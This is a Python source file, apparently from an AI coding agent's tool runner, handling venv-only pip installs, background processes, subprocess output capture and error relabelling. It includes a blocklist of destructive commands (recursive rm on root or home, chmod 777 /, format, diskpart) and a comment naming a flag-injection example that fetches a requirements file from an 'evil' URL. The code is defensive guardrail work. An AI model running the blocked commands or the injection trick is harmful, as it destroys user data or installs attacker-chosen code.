    # can break the running server. Require a workspace-local interpreter.
    _ws_s = str(workspace or "")
    _venv_py = None
    if manager == "pip":
        _venv_py = None
        _cands = (
            (Path(_ws_s) / ".venv" / "Scripts" / "python.exe",
             Path(_ws_s) / "venv" / "Scripts" / "python.exe",
             Path(_ws_s) / ".venv" / "bin" / "python",
             Path(_ws_s) / "venv" / "bin" / "python")
            if os.name == "nt" else
            (Path(_ws_s) / ".venv" / "bin" / "python",
             Path(_ws_s) / ".venv" / "bin" / "python3",
             Path(_ws_s) / "venv" / "bin" / "python",
             Path(_ws_s) / "venv" / "bin" / "python3")
        )
        for _cand in _cands:
            if _cand.exists():
                _venv_py = _cand
                break
        if _venv_py is None:
            return _tool_error_response(
                "PIP_NO_WORKSPACE_VENV",
                "pip refused: no .venv found in the workspace. Installing into the "
                "HiveMind server venv is not allowed (it would break the server). "
                "Create one first via run_bash: 'python -m venv .venv', then retry "
                "install_package (it will use .venv automatically).",
                tool="install_package")
        if _run_bash_shell_mode() == "powershell":
            _q_py = "'" + str(_venv_py).replace("'", "''") + "'"
            _cmd = f"& {_q_py} -m pip install --prefer-binary {packages}"
        else:
            _cmd = f'"{_venv_py.as_posix()}" -m pip install --prefer-binary {packages}'
    else:
        _cmd = _INSTALL_CMDS[manager].format(pkgs=packages)
    if dev and manager == "npm":
        _cmd += " --save-dev"
    from tools.runner import (
        _in_approved_funnel as _ap_funnel_cv,
        _run_inline_tool as _dispatch_bash,
    )
    _ap_tok = _ap_funnel_cv.set(True)
    try:
        _res = await _dispatch_bash(
            "run_bash", {"cmd": _cmd}, workspace_lock=workspace_lock or str(workspace),
        )
    finally:
        _ap_funnel_cv.reset(_ap_tok)
    _relabel_map = (
        ("RUN_BASH_NONZERO", "INSTALL_FAILED"),
        ("RUN_BASH_EXEC_ERROR", "INSTALL_EXEC_ERROR"),
        ("RUN_BASH_TIMEOUT", "INSTALL_TIMEOUT"),
        ("RUN_BASH_BLOCKED", "INSTALL_BLOCKED"),
    )
    _res_s = _res.lstrip()
    _matched_relabel = next(
        (pair for pair in _relabel_map if _res_s.startswith(f"[TOOL_ERROR:{pair[0]}]")),
        None,
    )
    if _matched_relabel is not None:
        _old_tag, _code = _matched_relabel
        _body = _res_s[len(f"[TOOL_ERROR:{_old_tag}]"):]
        _prefix_note = f"install_package: '{manager} install {packages}'"
        for _pat, _rep in (
            ("run_bash: run_bash exited with code", f"{_prefix_note} failed, exit code"),
            ("run_bash exited with code", f"{_prefix_note} failed, exit code"),
            ("run_bash: run_bash execution error", f"{_prefix_note} execution error"),
            ("run_bash execution error", f"{_prefix_note} execution error"),
            ("run_bash: run_bash timed out", f"{_prefix_note} timed out"),
            ("run_bash timed out", f"{_prefix_note} timed out"),
            ("run_bash: Command blocked:", f"{_prefix_note} blocked:"),
            ("run_bash blocked", f"{_prefix_note} blocked"),
        ):
            if _pat in _body:
                _body = _body.replace(_pat, _rep, 1)
                break
        if _body.lstrip().startswith("run_bash:"):
            _body = " " + _prefix_note + ": " + _body.lstrip()[len("run_bash:"):].lstrip()
        _body = _body.replace('"tool": "run_bash"', '"tool": "install_package"')
        _body = re.sub(r'"code"\s*:\s*"' + re.escape(_old_tag) + r'"', f'"code": "{_code}"', _body)
        _res = f"[TOOL_ERROR:{_code}]" + _body
    # SOURCE-BUILD-HINT (2026-09-15, broadened + shared 2026-10-17): when pip
    # has no prebuilt wheel for this venv's Python it silently switches to an
    # sdist build and the model gets a compiler wall. The old trigger only
    # matched "Building wheel for"/"Preparing metadata"/"config_win.py" - the
    # live pygame/3.14 run showed "Installing build dependencies" +
    # "Getting requirements to build wheel ... status 'error'" + a
    # FileNotFoundError instead, so no hint appeared and the model retried.
    # The same hint now also fires for a pip install run through run_bash (see
    # _pip_source_build_hint below): install_package is tier 99 and drops out at
    # small windows, and then run_bash is the only path the model has.
    if (
        _venv_py is not None
        and any(_p in _res for _p in _PIP_SOURCE_BUILD_MARKERS)
        and "[HINT] pip fell back to building from SOURCE" not in _res
    ):
        _res += _pip_source_build_hint(packages, str(_venv_py))
    return _res


def _background_head(res: dict) -> str:
    """First line for the model: the handle, and what happened to older processes."""
    state = "already running, not started again" if res.get("already_running") else "started"
    head = f"[background {state}] handle={res['handle']} pid={res['pid']}"
    if old := res.get("evicted"):
        head += (f"\n[NOTE] Process limit reached — OLDEST background process was "
                 f"evicted and terminated: handle={old.get('handle')} pid={old.get('pid')} "
                 f"cmd={old.get('cmd', '')!r}. Its old handle is now dead.")
    return head


async def _start_in_background(cmd: str, workspace: Path) -> str | tuple[str, int]:
    """Start *cmd* in the background. (output, exit code) if it ends at once,
    otherwise the text for the model with the handle and the first output."""
    from tools import background as bg
    res = await asyncio.to_thread(bg.start_background, cmd, cwd=str(workspace))
    if not res.get("ok"):
        return _tool_error_response("BACKGROUND_START_FAILED", str(res.get("error", "unknown")),
                                    tool="run_bash")
    handle = res["handle"]
    code = None if res.get("already_running") else await asyncio.to_thread(bg.wait_for_start, handle)
    output = bg.background_buffer(handle)
    if code is not None:
        await asyncio.to_thread(bg.stop_background, handle)
        return output, code
    return (f"{_background_head(res)}\n"
            "This command does not end by itself, so it keeps running in the background. "
            f"Output so far:\n{output.strip()[-4000:] or '(none yet)'}\n"
            f"Check it with get_background_output('{handle}'), "
            f"stop it with stop_background('{handle}'). To restart it, stop it first.")


async def _inline_tool_start_background(args: dict, _workspace: Path, _workspace_lock: str | None) -> str:
    from tools.background import start_background
    cmd = str(args.get("cmd", "")).strip()
    if not cmd:
        return _tool_error_response("INVALID_ARGUMENT", "start_background requires a non-empty 'cmd'.", tool="start_background")
    # run_bash-Blocklist (format/diskpart/Remove-Item -Recurse -Force etc.).
    _bl_hit = _bash_blocklisted(cmd)
    if _bl_hit:
        return _tool_error_response(
            "COMMAND_BLOCKED",
            f"Command blocked: dangerous pattern '{_bl_hit}' detected. "
            "Background processes cannot bypass the destructive-command blocklist.",
            tool="start_background", details={"cmd": cmd[:400]})
    if _bg_err := _bash_git_push_block_error(cmd, "start_background", "COMMAND_BLOCKED"):
        return _bg_err
    try:
        _bg_cwd = str(_workspace) if _workspace else None
        res = await asyncio.to_thread(start_background, cmd, cwd=_bg_cwd)
    except Exception as e:
        return _tool_error_response("BACKGROUND_START_FAILED", f"{type(e).__name__}: {str(e)[:160]}", tool="start_background")
    if not res.get("ok"):
        return _tool_error_response("BACKGROUND_START_FAILED", str(res.get("error", "unknown")), tool="start_background")
    return (f"{_background_head(res)}\n"
            f"Check output with get_background_output('{res['handle']}'), stop with stop_background('{res['handle']}'). "
            "If it ends by itself, wait for it with wait_s in get_background_output, not with sleep.")


# Shorter than the time after which an unused model is unloaded (10 min).
_BG_WAIT_MAX_S = 240


async def _wait_for_background_end(handle: str, wait_s: float) -> None:
    """Until the process ends, the time is up or the user wants something."""
    from infra.run_control import user_is_waiting
    from tools.background import is_running
    from tools.runner import _current_run_id
    run_id = _current_run_id.get()
    end = time.monotonic() + min(wait_s, _BG_WAIT_MAX_S)
    while is_running(handle) and time.monotonic() < end and not user_is_waiting(run_id):
        await asyncio.sleep(0.2)


async def _inline_tool_get_background_output(args: dict, _workspace: Path, _workspace_lock: str | None) -> str:
    from tools.background import get_background_output, list_background
    handle = str(args.get("handle", "")).strip()
    if not handle:
        _lst = list_background()
        if not _lst:
            return "[background: no running processes]"
        _lines = ["[background processes]"]
        for _e in _lst:
            _lines.append(f"- {_e['handle']} pid={_e['pid']} running={_e['running']} {_e['cmd']}")
        return "\n".join(_lines)
    try:
        await _wait_for_background_end(handle, float(args.get("wait_s") or 0))
    except (TypeError, ValueError):
        return _tool_error_response("INVALID_ARGUMENT", "wait_s must be a number of seconds.",
                                    tool="get_background_output")
    return await asyncio.to_thread(get_background_output, handle)


async def _inline_tool_stop_background(args: dict, _workspace: Path, _workspace_lock: str | None) -> str:
    from tools.background import stop_background
    handle = str(args.get("handle", "")).strip()
    if not handle:
        return _tool_error_response("INVALID_ARGUMENT", "stop_background requires a 'handle'.", tool="stop_background")
    ok = await asyncio.to_thread(stop_background, handle)
    return f"[background stopped: {handle}]" if ok else f"[background: no process '{handle}']"


async def _stream_proc(cmd: list[str], timeout_s: int, cwd: str, env: dict,
                       line_cap: int = 300) -> tuple[str, str, int, bool]:
    from collections import deque
    from tools.sandbox import (
        confine_and_start as _confine_and_start, kill_group_leftovers as _kill_group_leftovers,
        kill_tree_and_reap as _kill_tree_and_reap, spawn_kwargs as _spawn_kwargs,
    )
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdin=asyncio.subprocess.DEVNULL,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
        cwd=cwd,
        env=env,
        **_spawn_kwargs(held=True),
    )
    _job = _confine_and_start(proc)  # kills the held process itself if it cannot resume it
    LINE_CAP = line_cap
    MAX_LINE_BYTES = 65536

    class _HeadTailLineBuf:
        def __init__(self, cap: int) -> None:
            self.cap = max(1, int(cap))
            self.head_cap = min(60, self.cap // 4) if self.cap >= 4 else 0
            self.tail_cap = max(1, self.cap - self.head_cap)
            self.head: list[str] = []
            self.tail: deque[str] = deque(maxlen=self.tail_cap)
            self.total = 0

        def append(self, line: str) -> None:
            self.total += 1
            if len(self.head) < self.head_cap:
                self.head.append(line)
            else:
                self.tail.append(line)

        def render(self) -> str:
            if self.total <= self.cap:
                return "\n".join(self.head + list(self.tail))
            dropped = self.total - (len(self.head) + len(self.tail))
            banner = (
                f"[... {dropped} line(s) omitted of {self.total} total "
                f"(line cap {self.cap}) — narrow output with head/tail/sed -n/grep ...]"
            )
            return "\n".join(self.head + [banner] + list(self.tail))

    stdout_buf = _HeadTailLineBuf(LINE_CAP)
    stderr_buf = _HeadTailLineBuf(LINE_CAP)

    async def drain(stream, buf: _HeadTailLineBuf):
        if stream is None:
            return
        pending = bytearray()
        truncated = False
        try:
            while True:
                chunk = await stream.read(16384)
                if not chunk:
                    break
                start = 0
                while True:
                    nl = chunk.find(b"\n", start)
                    if nl == -1:
                        tail = chunk[start:]
                        if not truncated:
                            room = MAX_LINE_BYTES - len(pending)
                            if len(tail) > room:
                                pending.extend(tail[:room])
                                truncated = True
                            else:
                                pending.extend(tail)
                        break
                    seg = chunk[start:nl]
                    if not truncated:
                        room = MAX_LINE_BYTES - len(pending)
                        if len(seg) > room:
                            pending.extend(seg[:room])
                            truncated = True
                        else:
                            pending.extend(seg)
                    line_txt = pending.decode(errors="replace").rstrip("\r")
                    if truncated:
                        line_txt += " ...[line truncated]"
                    buf.append(line_txt)
                    pending.clear()
                    truncated = False
                    start = nl + 1
        finally:
            if pending:
                line_txt = pending.decode(errors="replace").rstrip("\r")
                if truncated:
                    line_txt += " ...[line truncated]"
                buf.append(line_txt)

    async def _run() -> None:
        readers = asyncio.gather(drain(proc.stdout, stdout_buf), drain(proc.stderr, stderr_buf))
        try:
            # proc.wait() may itself wait for the pipes, the return code does not.
            while proc.returncode is None and not readers.done():
                await asyncio.wait({readers}, timeout=0.1)
            if proc.returncode is not None:
                await asyncio.wait({readers}, timeout=1.0)
                if not readers.done():
                    # `server & other command`: the shell is done, the server
                    # holds the output open and would keep us here until the limit.
                    _kill_group_leftovers(proc)
                    stdout_buf.append("[note: the command left a process running. It was stopped "
                                      "together with the command. Use start_background for servers.]")
                    return
            await readers
            await proc.wait()
        finally:
            if not readers.done():
                readers.cancel()
                await asyncio.gather(readers, return_exceptions=True)

    try:
        try:
            await asyncio.wait_for(_run(), timeout=timeout_s)
        except asyncio.TimeoutError:
            # Spares the downstream /IM massacre on powershell.exe.
            if _job is not None:
                _job.terminate()
            try:
                await _kill_tree_and_reap(proc)
            except (OSError, RuntimeError, asyncio.CancelledError):
                try:
                    proc.kill()
                except OSError:
                    pass
            return stdout_buf.render(), stderr_buf.render(), -1, True
        except asyncio.CancelledError:
            if _job is not None:
                _job.terminate()
            try:
                await asyncio.shield(_kill_tree_and_reap(proc))
            except (OSError, RuntimeError, asyncio.CancelledError):
                try:
                    proc.kill()
                except OSError:
                    pass
            raise

        return stdout_buf.render(), stderr_buf.render(), proc.returncode or 0, False
    finally:
        _tr = getattr(proc, "_transport", None)
        if _tr is not None:
            _tr.close()
        if _job is not None:
            _job.close()


_DANGEROUS_RM_ROOT_RE = re.compile(
    r"\brm\s+(?:[^|&;\n]*\s)?(?:-[a-z]*[rR][a-z]*|--recursive)\s+"
    r"(?:(?:-[a-z]+|--\S*)\s+)*(?:[^|&;\n)\s]+\s+)*"
    r"""['"]?(?:/+(?:\*|['"]?(?:[\s;&|)]|$))|/[a-z]/(?:\*|['"]?(?:[\s;&|)]|$))|~(?:/+(?:\*|['"]?(?:[\s;&|)]|$))|['"]?(?:[\s;&|)]|$))|\.\.?(?:/+(?:\*|['"]?(?:[\s;&|)]|$))|['"]?(?:[\s;&|)]|$))|[a-z]:[/\\](?:\*|['"]?(?:[\s;&|)]|$)))""",
    re.IGNORECASE,
)
_DANGEROUS_CHMOD_ROOT_RE = re.compile(
    r"\bchmod\s+(?:(?:-[a-z]*R[a-z]*|--recursive)\s+)*0?777\s+/(?:\*|[\s;&|)]|$)",
    re.IGNORECASE,
)
_WIN_DANGEROUS_FORMAT_RE = re.compile(
    r"(?:^|[;&|(\n])\s*(?:cmd(?:\.exe)?\s+/[ck]\s+)?(?:[a-z]:[/\\][^\s;|&]*[/\\])?format(?:\.com|\.exe)?\s+(?:(?:/\S+\s+)*[a-z]:|\S+\s+[a-z]:)",
    re.IGNORECASE,
)
_WIN_DANGEROUS_DISKPART_RE = re.compile(
    r"(?:^|[;&|(\n])\s*(?:cmd(?:\.exe)?\s+/[ck]\s+)?(?:[a-z]:[/\\][^\s;|&]*[/\\])?diskpart(?:\.exe)?(?:\s|$|[;&|)])",
    re.IGNORECASE,
)


def _bash_blocklisted(cmd: str) -> str | None:
    _c = (cmd or "").strip().lower()
    pats = _DANGEROUS_PATTERNS + (_WIN_DANGEROUS_PATTERNS if sys.platform == "win32" else [])
    for _d in pats:
        if _d in _c:
            return _d
    if _DANGEROUS_RM_ROOT_RE.search(_c):
        return "rm -r <root/home/cwd>"
    if _DANGEROUS_CHMOD_ROOT_RE.search(_c):
        return "chmod 777 /"
    if sys.platform == "win32":
        if _WIN_DANGEROUS_FORMAT_RE.search(_c):
            return "format <drive>:"
        if _WIN_DANGEROUS_DISKPART_RE.search(_c):
            return "diskpart"
    return None


def _validate_install_packages(packages: str) -> tuple[bool, str]:


    p = str(packages or "").strip()
    if not p:
        return False, "packages is empty"
    if not _PKG_RE.fullmatch(p):
        bad = "".join(sorted({ch for ch in p if not _PKG_RE.fullmatch(ch)}))
        return False, f"unsupported characters: {bad!r}"
    # CLI flags through ('-r http://evil/x.txt' → pip install -r <URL>,
    for _tok in p.split():
        if _tok.startswith("-"):
            return False, f"package tokens must not start with '-' (flag injection): {_tok!r}"
    return True, p


def _ps_quote_path(cmd: str, raw_path: str) -> str:


    q = "'" + raw_path.replace("'", "''") + "'"
    return cmd.replace(raw_path, q, 1)
